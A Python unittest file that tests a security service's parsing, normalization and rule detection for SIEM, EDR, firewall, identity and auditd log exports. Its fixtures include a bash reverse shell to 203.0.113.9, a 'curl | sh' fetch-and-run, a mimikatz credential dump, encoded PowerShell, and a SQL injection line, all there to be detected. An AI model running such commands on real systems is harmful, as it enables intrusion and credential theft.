"""Log data attached to a case (SIEM / firewall / EDR / IdP exports) is read
without a parser per vendor, and joins the case only where it meets it.

Executed against the real code: services/fusion/external_logs.py (shapes, column
detection, the model fallback), rust/fusion_rs/src/map_other/external.rs and correlate.assemble.
"""
import gzip
import json
import os
import sys
import tempfile
import unittest
import unittest.mock

for _p in (os.path.dirname(os.path.abspath(__file__)),
           os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import S, X, lib  # noqa: E402
from services.fusion import correlate, schema  # noqa: E402
from services.fusion.mappers import map_external  # noqa: E402

ELASTIC = json.dumps({"hits": {"hits": [{"_source": {
    "@timestamp": "2026-10-01T10:00:00Z", "host": {"name": "WS01"}, "user": {"name": "CORP\\jdoe"},
    "source": {"ip": "10.0.0.5"}, "destination": {"ip": "185.220.101.4", "port": 443},
    "event": {"action": "allowed", "severity": 3}}}]}})
OKTA = "\n".join(json.dumps({"published": f"2026-10-01T10:0{i}:00Z", "actor": {"alternateId": "jdoe@corp.com"},
                             "client": {"ipAddress": "185.220.101.4"}, "eventType": "user.session.start",
                             "outcome": {"result": "FAILURE"}, "severity": "WARN"}) for i in range(5))
DEFENDER = ("Timestamp,DeviceName,AccountName,FileName,SHA256,ProcessCommandLine,AlertTitle,Severity\n"
            "2026-10-01T10:05:00Z,WS01,CORP\\jdoe,mimi.exe," + "a" * 64
            + ",mimi.exe sekurlsa::logonpasswords,Credential dumping,High\n"
            "2026-10-01T10:06:00Z,WS01,CORP\\jdoe,cmd.exe," + "b" * 64 + ",cmd /c whoami,Recon,Low\n")
CEF = ("Oct  1 10:00:00 fw01 CEF:0|Palo Alto Networks|PAN-OS|10.1|threat|Command and Control Traffic|8|"
       "rt=2026-10-01T10:00:00Z src=10.0.0.5 dst=185.220.101.4 suser=CORP\\jdoe dhost=evil-c2.com act=alert\n") * 3
LEEF = ("LEEF:1.0|Microsoft|MSExchange|2016|15345|src=10.50.1.1\tdst=2.10.20.20\tsev=5"
        "\tdevTime=2026-10-01T10:00:00Z\tusrName=CORP\\jdoe\n") * 3
FORTI = "\n".join(f'date=2026-10-01 time=10:0{i}:00 devname="FG100" srcip=10.0.0.5 dstip=185.220.101.{i} '
                  f'action="deny" user="jdoe" level="warning"' for i in range(4))
FREE = ("2026-10-01 10:00:01 sshd[311]: Failed password for CORP\\jdoe from 185.220.101.4 port 22 ssh2\n"
        "service restarted\n"
        "2026-10-01 10:00:09 sshd[311]: Accepted password for CORP\\jdoe from 185.220.101.4 port 22 ssh2\n")


def _read(text):
    fmt, rows = X.parse(text)
    m = X.detect_columns(rows) if rows else {}
    return fmt, m, (X.normalize(rows, m) if rows else [])


class Shapes(unittest.TestCase):
    """One reader per SHAPE; the columns are found from the schemas' names."""

    def test_each_export_is_recognized_with_its_columns(self):
        for name, text, fmt, want in (
                ("elastic", ELASTIC, "json", {"ts": "@timestamp", "host": "host.name", "user": "user.name",
                                              "src_ip": "source.ip", "dst_ip": "destination.ip"}),
                ("okta", OKTA, "jsonl", {"ts": "published", "user": "actor.alternateId",
                                         "src_ip": "client.ipAddress", "rule": "eventType"}),
                ("okta alert", OKTA + "\n" + json.dumps({"published": "2026-10-01T10:09:00Z",
                                                         "displayMessage": "Password spray", "eventType": "x"}),
                 "jsonl", {"rule": "displayMessage"}),
                ("defender", DEFENDER, "csv", {"ts": "Timestamp", "host": "DeviceName", "hash": "SHA256",
                                               "rule": "AlertTitle", "severity": "Severity"}),
                ("cef", CEF, "cef", {"ts": "rt", "src_ip": "src", "dst_ip": "dst", "user": "suser",
                                     "domain": "dhost", "rule": "cefname"}),
                ("leef", LEEF, "leef", {"src_ip": "src", "dst_ip": "dst", "severity": "sev"}),
                ("fortigate", FORTI, "kv", {"ts": "date", "src_ip": "srcip", "dst_ip": "dstip"})):
            with self.subTest(name):
                got_fmt, m, rows = _read(text)
                self.assertEqual(fmt, got_fmt)
                for f, col in want.items():
                    self.assertEqual(col, m.get(f), (f, m))
                self.assertTrue(rows and rows[0]["n"])

    def test_values_are_normalized(self):
        _, m, rows = _read(DEFENDER)
        self.assertTrue(X.recognized(rows))
        self.assertEqual(["high", "low"], [r["n"]["severity"] for r in rows])
        self.assertEqual("2026-10-01T10:05:00", rows[0]["n"]["ts"][:19])
        _, _, rows = _read(CEF)
        self.assertEqual("high", rows[0]["n"]["severity"], "CEF 0..10: 8 is high")
        _, _, rows = _read(FORTI)
        self.assertEqual("2026-10-01T10:01:00", rows[1]["n"]["ts"][:19], "date + time columns joined")
        self.assertNotIn("severity", rows[0]["n"], "'warning' is an operational level, not an alert")
        _, _, rows = _read(OKTA)
        self.assertNotIn("severity", rows[0]["n"])

    def test_unknown_column_names_are_found_by_their_values(self):
        text = "when,who,peer,what\n" + "\n".join(
            f"2026-10-01T10:0{i}:00Z,CORP\\u{i},185.220.101.{i},x" for i in range(5))
        _, m, _ = _read(text)
        self.assertEqual({"ts": "when", "user": "who", "src_ip": "peer"}, {k: m[k] for k in ("ts", "user", "src_ip")})

    def test_a_records_own_column_beats_a_nested_childs(self):
        """An M365 incident carries its own severity and each alert's; the
        incident's is the row's. OCSF severity_id is a severity too."""
        rows = [{"createdTime": "2026-10-01T10:05:00Z", "incidentName": "Multi-stage incident", "severity": "medium",
                 "alerts.severity": "low", "alerts.title": "x"}] * 3
        n = X.normalize(rows, X.detect_columns(rows))
        self.assertEqual("medium", n[0]["n"]["severity"])
        rows = [{"time": 1790849100000, "type": "INCIDENT_CREATION", "severity_id": 4, "type_id": 8075}] * 3
        self.assertEqual("high", X.normalize(rows, X.detect_columns(rows))[0]["n"]["severity"])

    def test_a_rows_own_time_zone_is_honoured(self):
        """Sophos XG writes local date + time and names the zone; a time with its
        own offset keeps it."""
        def ts(row):
            return X.normalize([row] * 3, X.detect_columns([row] * 3))[0]["n"]["ts"]
        self.assertEqual("2020-05-18T12:38:48", ts({"date": "2020-05-18", "time": "14:38:48", "timezone": "CEST",
                                                    "src_ip": "10.0.0.5"}))
        self.assertEqual("2017-01-31T08:46:19", ts({"date": "2017-01-31", "time": "14:16:19", "timezone": "+05:30",
                                                    "src_ip": "10.0.0.5"}))
        self.assertEqual("2017-01-31T14:16:19", ts({"timestamp": "2017-01-31T14:16:19Z", "timezone": "IST",
                                                    "src_ip": "10.0.0.5"}))

    def test_a_windows_event_level_is_no_severity(self):
        """Winlogbeat's event.severity is the Windows Level: 4 = Information."""
        rows = [{"@timestamp": "2024-04-22T09:31:15Z", "event.severity": 4, "event.code": "257",
                 "winlog.channel": "Microsoft-Windows-DNSServer/Analytical", "winlog.computer_name": "DC01"}] * 3
        self.assertNotIn("severity", X.detect_columns(rows))
        rows = [{"timestamp": "2026-10-01T10:05:00Z", "severity": 4, "DeviceName": "WS01", "Title": "x"}] * 3
        self.assertEqual("severity", X.detect_columns(rows)["severity"], "an EDR's 1..5 still counts")

    def test_a_relay_is_not_the_subject(self):
        """A container's / collector's host name says where the log passed, not
        which machine the event is about."""
        rows = [{"time": "2026-10-01T10:05:00Z", "container.host_name": "k8s-node-7", "device_name": "WS01.corp.local",
                 "collector.hostname": "siem-collector-1", "type_id": 8031}] * 3
        self.assertEqual("device_name", X.detect_columns(rows)["host"])

    def test_one_bad_spot_in_event_xml_loses_only_itself(self):
        ev = ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='P'/>"
              "<EventID>4104</EventID><Channel>Microsoft-Windows-PowerShell/Operational</Channel></System>"
              "<EventData><Data Name='ScriptBlockText'>Get-DomainComputer {n}</Data></EventData></Event>")
        text = "\r\n".join([ev.format(n=1), "garbage & < here", ev.format(n=2), ev.format(n=3).replace("</Data>", "")])
        _, rows, _ = X.read(text)
        self.assertEqual(["Get-DomainComputer 1", "Get-DomainComputer 2"], [r["ScriptBlockText"] for r in rows])

    def test_gzip_and_utf16_are_read(self):
        d = tempfile.mkdtemp()
        p = os.path.join(d, "a.gz")
        with gzip.open(p, "wb") as f:
            f.write(DEFENDER.encode())
        self.assertEqual(DEFENDER, X.read_text(p))
        p2 = os.path.join(d, "b.csv")
        with open(p2, "wb") as f:
            f.write(DEFENDER.encode("utf-16"))
        self.assertEqual(DEFENDER, X.read_text(p2))

    def test_free_text_is_not_a_structure(self):
        self.assertEqual(("", []), X.parse(FREE))

    def test_auditd_enriched_separator_is_not_a_line_break(self):
        d = tempfile.mkdtemp()
        p = os.path.join(d, "audit.log")
        rec = ("type=ADD_USER msg=audit(1722960000.100:%d): pid=1 uid=0 auid=0 ses=1 msg='op=adding user "
               "id=1001 exe=\"/usr/sbin/useradd\" hostname=web01 addr=? terminal=pts/0 res=success'\x1dUID=\"root\"\n")
        with open(p, "w") as f:
            f.write("".join(rec % i for i in range(5)))
        fm, rows, left = X.read(X.read_text(p))
        self.assertEqual(("kv", 5, 0), (fm, len(rows), len(left)))
        self.assertEqual(("ADD_USER", "/usr/sbin/useradd", "root"), (rows[0]["type"], rows[0]["exe"], rows[0]["UID"]))

    def test_auditd_path_records_stay_structured(self):
        # PATH / CWD records have no host or address; as text no auditd rule saw them.
        text = "\n".join(f"type=CWD msg=audit(1764000000.{i}:{i}): cwd=\"/etc\"\n"
                          f"type=PATH msg=audit(1764000000.{i}:{i}): item=0 name=\"sudoers\" inode=1 nametype=NORMAL"
                          for i in range(3))
        fm, rows, _ = X.read(text)
        self.assertTrue(X.recognized(X.normalize(rows, X.detect_columns(rows))))
        self.assertEqual("/etc/sudoers", [r for r in rows if r["type"] == "PATH"][0]["full_path"])

    def test_auditd_command_learns_who_ran_it(self):
        # One event is several records: the command stands in one, the account and the terminal in another.
        text = "\n".join(f'type=SYSCALL msg=audit(1764000000.{i}:{i}): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 uid=33 euid=33 '
                         f'auid=4294967295 tty=pts0 comm="id" exe="/usr/bin/id"\x1dARCH=x86_64 SYSCALL=execve AUID="unset" UID="www-data" EUID="www-data"\n'
                         f'type=EXECVE msg=audit(1764000000.{i}:{i}): argc=1 a0="id"\n'
                         f'type=PATH msg=audit(1764000000.{i}:{i}): item=0 name="/usr/bin/id" ouid=0 nametype=NORMAL\x1dOUID="root"' for i in range(3))
        with tempfile.NamedTemporaryFile("w", suffix=".log") as f:
            f.write(text)
            f.flush()
            text = X.read_text(f.name)
        _, rows, _ = X.read(text)
        run = [r for r in rows if r["type"] == "EXECVE"][0]
        self.assertEqual(("id", "www-data", "pts0", "4294967295"), (run["CommandLine"], run["user"], run["tty"], run["auid"]))
        self.assertEqual("run", [r for r in rows if r["type"] == "PATH"][0]["intact.opened"])
        out = X._read_piece("c", "r", text, lambda *a, **k: None, use_model=False)[0]
        self.assertIn("Web Server Account Works at a Terminal Without a Sign-in", str([r["n"].get("detected_by") for r in out]))

    def test_auditd_command_counts_once_for_a_process(self):
        # auditd writes the command again for each file that a program touches: one `find /` was 4,008 commands.
        cmd = "chmod\0u+s\0/tmp/x".encode().hex().upper()
        text = "\n".join(f'type=SYSCALL msg=audit(1764000000.{i}:{i}): arch=c000003e syscall=257 success=no exit=-13 a0=1 a1=2 a2=0 pid={70 + i // 4} uid=1000 euid=1000 comm="chmod"\n'
                         f'type=PROCTITLE msg=audit(1764000000.{i}:{i}): proctitle={cmd}' for i in range(8))
        text += ('\ntype=SYSCALL msg=audit(1764000009.1:90): arch=c000003e syscall=59 success=yes exit=0 pid=99 uid=0 euid=0 comm="chmod" exe="/usr/bin/chmod"\n'
                 'type=EXECVE msg=audit(1764000009.1:90): argc=3 a0="chmod" a1="u+s" a2="/tmp/y"\n'
                 f'type=PROCTITLE msg=audit(1764000009.1:90): proctitle={cmd}')
        out = X._read_piece("c", "r", text, lambda *a, **k: None, use_model=False)[0]
        hit = [r["raw"]["CommandLine"] for r in out if "Setuid Using Chmod" in str(r["n"].get("detected_by"))]
        self.assertEqual(["chmod u+s /tmp/x", "chmod u+s /tmp/x", "chmod u+s /tmp/y"], hit)   # two processes, and the full command

    def test_a_linux_program_with_exe_in_its_command_is_not_windows(self):
        def kind(image, cmd):
            return {t[0] for t in S.profiles({"User": "bob", "Image": image, "CommandLine": cmd})}
        self.assertEqual({"linux"}, kind("/usr/bin/curl", "curl -O http://10.0.0.5/setup.exe"))
        self.assertEqual({"linux"}, kind("/usr/bin/curl", "curl http://10.0.0.5/?q=require('child_process').execSync('id')"))
        self.assertEqual({"windows"}, kind("curl", "curl.exe -O http://10.0.0.5/a"))

    def test_auditd_plain_read_of_a_settings_file_is_context(self):
        # The rules for "changed" settings match each record that names the file: 516 of 516 were reads on six servers.
        def level(flags, call=257):
            text = "\n".join(f'type=SYSCALL msg=audit(1764000000.{i}:{i}): arch=c000003e syscall={call} success=yes exit=3 a0=1 a1=2 a2={flags} uid=0 euid=0 comm="sh" exe="/usr/bin/dash"\n'
                             f'type=PATH msg=audit(1764000000.{i}:{i}): item=0 name="/etc/profile" ouid=0 nametype=NORMAL' for i in range(3))
            out = X._read_piece("c", "r", text, lambda *a, **k: None, use_model=False)[0]
            return {r["n"].get("severity") for r in out if "Shell Configuration" in str(r["n"].get("detected_by"))}
        self.assertEqual({"low"}, level("80000"))
        self.assertEqual({"low"}, level("0", 89))
        self.assertEqual({"medium"}, level("241"))                 # O_WRONLY|O_CREAT|O_TRUNC
        self.assertEqual({"medium"}, level("80002"))               # O_RDWR

    def test_ansible_module_is_context_only_as_a_whole_command(self):
        run = "/bin/sh -c echo BECOME-SUCCESS-" + "abcd" * 8 + " ; /usr/bin/python3 /home/ops/.ansible/tmp/ansible-tmp-1761310099.13-167921-2148/AnsiballZ_setup.py"

        def level(more="", cmd=run):
            cmd += more
            rows = [{"timestamp": f"2026-12-20T10:00:0{i}Z", "User": "root", "Image": "/usr/bin/sh", "CommandLine": cmd} for i in range(3)]
            out = X._read_piece("c", "r", json.dumps(rows), lambda *a, **k: None, use_model=False)[0]
            return {r["n"].get("severity") for r in out if r["n"].get("detected_by")}
        self.assertEqual({"low"}, level())
        self.assertEqual({"low"}, level(cmd="/bin/sh -c rm -f -r /home/ops/.ansible/tmp/ansible-tmp-17.1-2-3/ > /dev/null 2>&1 && sleep 0"))
        self.assertEqual({"low"}, level(cmd='/bin/sh -c ( umask 77 && mkdir -p "` echo /home/ops/.ansible/tmp `"&& mkdir "` echo /home/ops/.ansible/tmp/ansible-tmp-17.1-2-3 `" )'))
        self.assertEqual({"low"}, level(cmd="/bin/sh -c sudo -H -S -n  -u root /bin/sh -c 'echo BECOME-SUCCESS-" + "abcd" * 8 + " ; /usr/bin/python3 /home/ops/.ansible/tmp/ansible-tmp-17.1-2-3/AnsiballZ_stat.py' && sleep 0"))
        for more in (" ; /tmp/x", " && curl 203.0.113.9 | sh", " /tmp/x"):
            self.assertNotEqual({"low"}, level(more))

    def test_auditd_user_space_record_fields(self):
        _, (row,), _ = X.read("type=SERVICE_STOP msg=audit(1722965459.146:15207): pid=1 uid=0 auid=4294967295 "
                        "ses=4294967295 subj=unconfined msg='unit=auditd comm=\"systemd\" "
                        "exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'"
                        "UID=\"root\" AUID=\"unset\"")
        self.assertEqual(("auditd", "systemd", "success", "audit(1722965459.146:15207)"),
                         (row.get("unit"), row.get("comm"), row.get("res"), row.get("msg")))
        self.assertNotIn("hostname", row)                  # "?" is none

    def test_cisco_estreamer_intrusion_event(self):
        # A bare dash ("Impact":-) broke the JSON; PriorityID is the IDS scale (1 = worst);
        # the rule is IntrusionRuleMessage; UserID 9999997 is "no authentication", no user.
        line = ('{"EventType":"IntrusionEvent", "EventSecond":1740804347, "InitiatorIP":"23.48.99.12", '
                '"ResponderIP":"172.16.3.110", "ResponderPort":51500, "PriorityID":%d, "SignatureID":62710, '
                '"Impact":-, "IntrusionRuleMessage":"MALWARE-OTHER Win.Malware.Lumma variant download attempt", '
                '"UserID":9999997}')
        fm, rows, _ = X.read("\n".join(line % p for p in (1, 1, 2, 3)))
        n = X.normalize(rows, X.detect_columns(rows))
        self.assertEqual("jsonl", fm)
        self.assertEqual(["high", "high", "medium", "low"], [r["n"].get("severity") for r in n])
        self.assertEqual("MALWARE-OTHER Win.Malware.Lumma variant download attempt", n[0]["n"]["rule"])
        self.assertNotIn("user", n[0]["n"])

    def test_a_dash_is_no_user(self):
        # 4688 by a service: TargetUserName "-", the account is the subject.
        rows = [{"TimeCreated": "2026-10-01T10:00:00Z", "Computer": "WS01", "SubjectUserName": "AR-WIN-DC$",
                 "TargetUserName": "-", "NewProcessName": "C:\\Windows\\System32\\cmd.exe"}] * 3
        n = X.normalize(rows, X.detect_columns(rows))
        self.assertEqual("AR-WIN-DC$", n[0]["n"].get("user"))

    def test_splunk_search_export_is_unwrapped(self):
        line = ('{"preview":false,"result":{"eventType":"AwsApiCall","eventName":"UpdateSAMLProvider",'
                '"sourceIPAddress":"66.176.252.11","userIdentity.principalId":"AROA:rsoto@splunk.local"}}')
        fm, rows, _ = X.read("\n".join([line] * 3))
        self.assertEqual(("jsonl", "UpdateSAMLProvider"), (fm, rows[0].get("eventName")))
        self.assertNotIn("preview", rows[0])

    def test_name_value_pairs_are_fields(self):
        # Google Reports keeps an event's details as [{"name": ..., "value"/"multiValue": ...}]
        r = X.sigma_event(X._flat({"event": {"name": "login_failure", "parameters": [
            {"name": "login_type", "value": "google_password"},
            {"name": "login_challenge_method", "multiValue": ["password", "google_authenticator"]}]}}))
        self.assertEqual("google_password", r["event.parameters.login_type"])
        self.assertEqual("password, google_authenticator", r["event.parameters.login_challenge_method"])
        self.assertIn("event.parameters", r)                # the JSON text stays
        self.assertNotIn("x.a", X.sigma_event(X._flat({"x": [{"a": 1, "b": 2, "c": 3, "d": 4}, {"a": 5}]})))  # not pairs
        self.assertEqual(1, X.sigma_event(X._flat({"x": [{"a": 1, "b": 2, "c": 3, "d": 4}]}))["x.a"])  # one object
        # For the rules only: an O365 "Parameters" pair named Priority once became the
        # severity column, so every transport-rule change read as an alert.
        rows = [{"CreationTime": "2026-10-01T10:00:00", "Operation": "New-TransportRule", "UserId": "a@b.com",
                 "Parameters": [{"Name": "Priority", "Value": "2"}, {"Name": "Name", "Value": "fwd"}]}] * 3
        fm, got, _ = X.read("\n".join(__import__("json").dumps(r) for r in rows))
        n = X.normalize(got, X.detect_columns(got))
        self.assertIsNone(n[0]["n"].get("severity"))

    def test_a_change_list_has_old_and_new_fields(self):
        r = X.sigma_event(X._flat({"Operation": "Update user.", "ModifiedProperties": [
            {"Name": "StrongAuthenticationMethod", "NewValue": "[{MethodType: 6}]", "OldValue": "[]"}]}))
        self.assertEqual("[{MethodType: 6}]", r["ModifiedProperties.StrongAuthenticationMethod.NewValue"])
        self.assertEqual("[]", r["ModifiedProperties.StrongAuthenticationMethod.OldValue"])
        r = X.sigma_event(X._flat({"targetResources": {"modifiedProperties": [
            {"displayName": "AccountEnabled", "oldValue": "[false]", "newValue": "[true]"}]}}))
        self.assertEqual("[true]", r["targetResources.modifiedProperties.AccountEnabled.NewValue"])

    def test_github_audit_actor_is_the_user(self):
        # A GitHub audit record names who did it only as "actor"; without it the file was
        # "not recognised" and read as text, so no GitHub rule ever ran on it.
        rows = [{"@timestamp": 1736845067149, "action": "repo.destroy", "actor": "P4T12ICK", "actor_id": 8362376,
                 "org": "pbtest2", "repo": "pbtest2/pbtest2"}] * 3
        n = X.normalize(rows, X.detect_columns(rows))
        self.assertEqual("P4T12ICK", n[0]["n"].get("user"))
        self.assertTrue(X.recognized(n))

    def test_osquery_host_identifier_is_the_host(self):
        # Rows of other osquery tables carry nothing else to join on; without the host
        # the file was "not recognised" and read as text, so no process rule ran.
        rows = [{"name": "pack_osquery", "hostIdentifier": "MacBookPro", "calendarTime": "Thu Feb 19 13:49:32 2026 UTC",
                 "action": "added", "columns": {"version": "5.10"}}] * 3
        n = X.normalize([X._flat(r) for r in rows], X.detect_columns([X._flat(r) for r in rows]))
        self.assertEqual("MacBookPro", n[0]["n"].get("host"))
        self.assertTrue(X.recognized(n))

    def test_squid_native_access_log(self):
        # Padded columns and "TCP_MISS/200": read as unnamed columns, no web rule saw it.
        text = "\n".join(["1157689312.049   5006 10.105.21.199 TCP_MISS/200 19763 CONNECT login.yahoo.com:443 "
                          "badeyek DIRECT/209.73.177.115 -",
                          "1157689320.327    864 10.105.21.199 TCP_DENIED/403 10182 GET http://evil.example/x.jsp?cmd=id "
                          "- NONE/- text/html"] * 3)
        fm, rows, _ = X.read(text)
        self.assertEqual("squid-native", fm)
        self.assertEqual({"src_ip": "10.105.21.199", "action": "TCP_DENIED", "status": "403", "method": "GET",
                          "url": "http://evil.example/x.jsp?cmd=id", "hierarchy": "NONE"},
                         {k: rows[1][k] for k in ("src_ip", "action", "status", "method", "url", "hierarchy")})
        self.assertNotIn("dst_ip", rows[1])                 # "-" is empty
        self.assertNotIn("user", rows[1])


class ProcessTables(unittest.TestCase):
    """A table with the plainest names, "process" and "cmdline", got no rule about processes at all (2026-12-28)."""

    def test_each_way_to_name_a_program_gets_the_rules(self):
        cmd, exe = "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        for names in (("process", "cmdline", "parent_process"), ("Process", "Command Line", "Parent Process"), ("Process Path", "CommandLine", "Parent"), ("image_path", "command_line", "parent"),
                      ("process.executable", "process.command_line", "process.parent.name"), ("process_name", "process_cmdline", "parent_name"),
                      ("action_process_image_path", "action_process_image_command_line", "actor_process_image_name")):
            for program in (exe, "powershell.exe"):
                row = {"timestamp": "2026-12-20T10:00:00Z", "host": "ws01", "user": "ann", **dict(zip(names, (program, cmd, "winword.exe")))}
                with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
                    got = list(X._read_piece("c", "r", "\n".join([json.dumps(row)] * 3), lambda *a: None)[0])[0]["n"]
                self.assertEqual("high", got.get("severity"), (names, program))
                self.assertGreater(len(got["detected_by"]), 2, (names, program))

    def test_a_backslash_in_a_command_is_no_windows(self):
        for line in (r"tr -d \\000-\\011", r"sed -e s/a/\\n/", r"find /usr/lib/php -maxdepth 1 -printf %f\n"):
            table = {"timestamp": "2026-12-20T10:00:00Z", "host": "web1", "user": "root", "process": line.split()[0], "cmdline": line}
            args = " ".join(f'a{i}="{w}"' for i, w in enumerate(line.split()))
            for row in (table, f"type=EXECVE msg=audit(1766224800.0:7): argc={len(line.split())} {args}"):
                self.assertFalse(_loud(_told([row] * 3)), row)

    def test_a_plain_table_of_each_kind_gets_the_rules_of_its_kind(self):
        """Files, registry, connections and names that were asked, under the names that people give them."""
        reg = r"C:\Windows\System32\regsvr32.exe"
        for want, row in (
                ("lsass", {"process": r"C:\Windows\System32\rundll32.exe", "file_path": r"C:\Windows\Temp\lsass.dmp", "action": "FileCreated"}),
                ("Defender", {"process": "a.exe", "registry_key": r"HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender", "registry_value_name": "DisableAntiSpyware", "registry_value_data": "1", "event_type": "registry_set"}),
                ("Regsvr32", {"process": reg, "src_ip": "10.0.0.5", "dst_ip": "203.0.113.9", "dst_port": 443}),
                ("Shell", {"parent": "apache2", "command": "bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'"}),
                ("Mining", {"domain": "pool.minexmr.com", "record_type": "A"})):
            row = {"timestamp": "2026-12-20T10:00:00Z", "host": "ws01", "user": "ann", **row}
            with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
                got = list(X._read_piece("c", "r", "\n".join([json.dumps(row)] * 3), lambda *a: None)[0])[0]["n"]
            self.assertIn(want.lower(), str(got.get("detected_by")).lower(), row)

    def test_an_ordinary_row_of_a_plain_table_is_quiet(self):
        for row in ({"process": r"C:\Program Files\Google\Chrome\Application\chrome.exe", "src_ip": "10.0.0.5", "dst_ip": "203.0.113.9", "dst_port": 443},
                    {"process": "winword.exe", "file_path": r"C:\Users\ann\Documents\plan.docx", "action": "modified"},
                    {"process": "nginx", "command": "nginx -g 'daemon off;'", "parent": "systemd"},
                    {"filename": "/shared/plan.docx", "action": "created", "user": "ann"},
                    {"domain": "www.example.org", "record_type": "A"}):
            row = {"timestamp": "2026-12-20T10:00:00Z", "host": "ws01", "user": "ann", **row}
            with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
                got = list(X._read_piece("c", "r", "\n".join([json.dumps(row)] * 3), lambda *a: None)[0])[0]["n"]
            self.assertIsNone(got.get("detected_by"), row)

    def test_a_program_that_only_wrote_a_line_started_nothing(self):
        row = {"timestamp": "2026-12-20T10:00:00Z", "host": "web01", "process": "sshd", "message": "Accepted password for ann"}
        got = list(X._read_piece("c", "r", "\n".join([json.dumps(row)] * 3), lambda *a: None)[0])[0]["n"]
        self.assertIsNone(got.get("detected_by"))


def _told(rows, names=()):
    with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
        return [r["n"] for r in list(X._read_piece("c", "r", "\n".join(r if isinstance(r, str) else json.dumps(r) for r in rows), lambda *a: None)[0])]


def _over_all(rows):
    """The findings that need all parts of an upload."""
    counts = X.native.sigma().counts()
    with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
        counts.add(X._read_piece("c", "r", "\n".join(rows), lambda *a: None)[1].get("counted"))
    return [r["n"] for r in counts.rows()]


def _loud(rows):
    return {d for n in rows if n.get("severity") in ("medium", "high", "critical") for d in n.get("detected_by") or []}


class CollectorText(unittest.TestCase):
    """Docker, Kubernetes, Elastic and Sentinel keep the line of the program in one column; an attack in it had no finding."""

    def test_a_web_line_in_a_collectors_column_gets_the_web_rules(self):
        line = '203.0.113.9 - - [20/Dec/2026:10:00:00 +0000] "GET /a.php?id=1%20UNION%20SELECT%20user,password%20FROM%20users-- HTTP/1.1" 200 12 "-" "sqlmap/1.8"'
        for outer in ({"log": line + "\n", "stream": "stdout", "time": "2026-12-20T10:00:00.1Z"},
                      {"log": line, "kubernetes": {"pod_name": "shop-1", "host": "node-1"}},
                      {"@timestamp": "2026-12-20T10:00:00Z", "message": line, "host": {"name": "web-1"}},
                      {"TimeGenerated": "2026-12-20T10:00:00Z", "Message": line}):
            got = _told([outer] * 3)
            self.assertEqual("203.0.113.9", got[0].get("src_ip"), outer)
            self.assertTrue(_loud(got), outer)

    def test_json_in_a_collectors_column_is_that_log_and_other_text_stays(self):
        trail = {"eventVersion": "1.08", "eventTime": "2026-12-20T10:00:00Z", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging", "awsRegion": "eu-west-1",
                 "sourceIPAddress": "203.0.113.9", "userAgent": "aws-cli/2", "userIdentity": {"type": "IAMUser", "userName": "ann", "arn": "arn:aws:iam::111122223333:user/ann"},
                 "requestParameters": {"name": "main"}}
        self.assertTrue(_loud(_told([{"log": json.dumps(trail) + "\n", "stream": "stdout", "time": "2026-12-20T10:00:00Z"}] * 3)))
        with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
            rows = list(X._read_piece("c", "r", "\n".join([json.dumps({"log": "job {7} finished", "stream": "stdout", "time": "2026-12-20T10:00:00Z"})] * 3), lambda *a: None)[0])
        self.assertEqual("job {7} finished", rows[0]["raw"]["log"])

    def test_windows_events_of_fluentd_and_fluent_bit(self):
        said = "The audit log was cleared.\r\nSubject:\r\n\tSecurity ID:\tS-1-5-21-1\r\n\tAccount Name:\tann\r\n\tDomain Name:\tCORP\r\n\tLogon ID:\t0x1"
        for row in ({"channel": "security", "event_id": "1102", "source_name": "Microsoft-Windows-Eventlog", "computer_name": "ws01", "description": said, "string_inserts": "ann, CORP",
                     "time_generated": "2026-12-20 10:00:00 +0000", "record_number": "7", "event_type": "information"},
                    {"ProviderName": "Microsoft-Windows-Eventlog", "EventID": 1102, "Channel": "Security", "Computer": "ws01", "Message": said, "StringInserts": ["ann", "CORP"],
                     "TimeCreated": "2026-12-20 10:00:00 +0000", "EventRecordID": 7}):
            got = _told([row] * 3)
            self.assertTrue(_loud(got), row)
            self.assertEqual("ws01", got[0].get("host"))

    def test_a_computer_that_gets_its_own_ticket_is_no_attack(self):
        said = "A Kerberos authentication ticket (TGT) was requested.\r\nAccount Information:\r\n\tAccount Name:\tWS01$\r\nAdditional Information:\r\n\tPre-Authentication Type:\t2\r\nCertificate Information:\r\n\tCertificate Thumbprint:\t?"
        row = {"channel": "security", "event_id": "4768", "source_name": "Microsoft-Windows-Security-Auditing", "computer_name": "dc01", "description": said,
               "time_generated": "2026-12-20 10:00:00 +0000", "record_number": "7"}
        self.assertFalse(_loud(_told([row] * 3)))


class SmallTables(unittest.TestCase):
    @staticmethod
    def _table(words, users=1, **more):
        return [{"time": f"2026-12-20T10:{i // 60:02}:{i % 60:02}Z", "username": f"user{i % users}", "ip": "203.0.113.9", **{k: v[min(i // 30, len(v) - 1)] for k, v in words.items()}, **more}
                for i in range(31)]

    def test_a_table_of_people_addresses_and_results_is_a_sign_in_table(self):
        self.assertTrue(_loud(_told(self._table({"result": ["failed", "success"]}))))
        self.assertTrue(_loud(_told(self._table({"status": ["Failure"]}, users=30))))

    def test_the_same_table_about_other_work_is_none(self):
        self.assertFalse(_loud(_told(self._table({"result": ["failed", "success"]}, action="delete file"))))
        self.assertFalse(_loud(_told(self._table({"status": ["failed", "success"]}, file="report.docx"))))

    def test_a_plain_table_of_services_tasks_members_and_statements(self):
        def names(**row):
            return " ".join(_loud(_told([{"timestamp": "2026-12-20T10:00:01Z", "host": "ws01", **row}])))
        service = lambda path: names(action="service_created", service_name="abc", service_path=path)  # noqa: E731
        self.assertIn("Service Installation", service("%COMSPEC% /c echo x > \\\\.\\pipe\\abc"))
        self.assertEqual("", service("C:\\Program Files\\Example\\updater.exe /svc"))
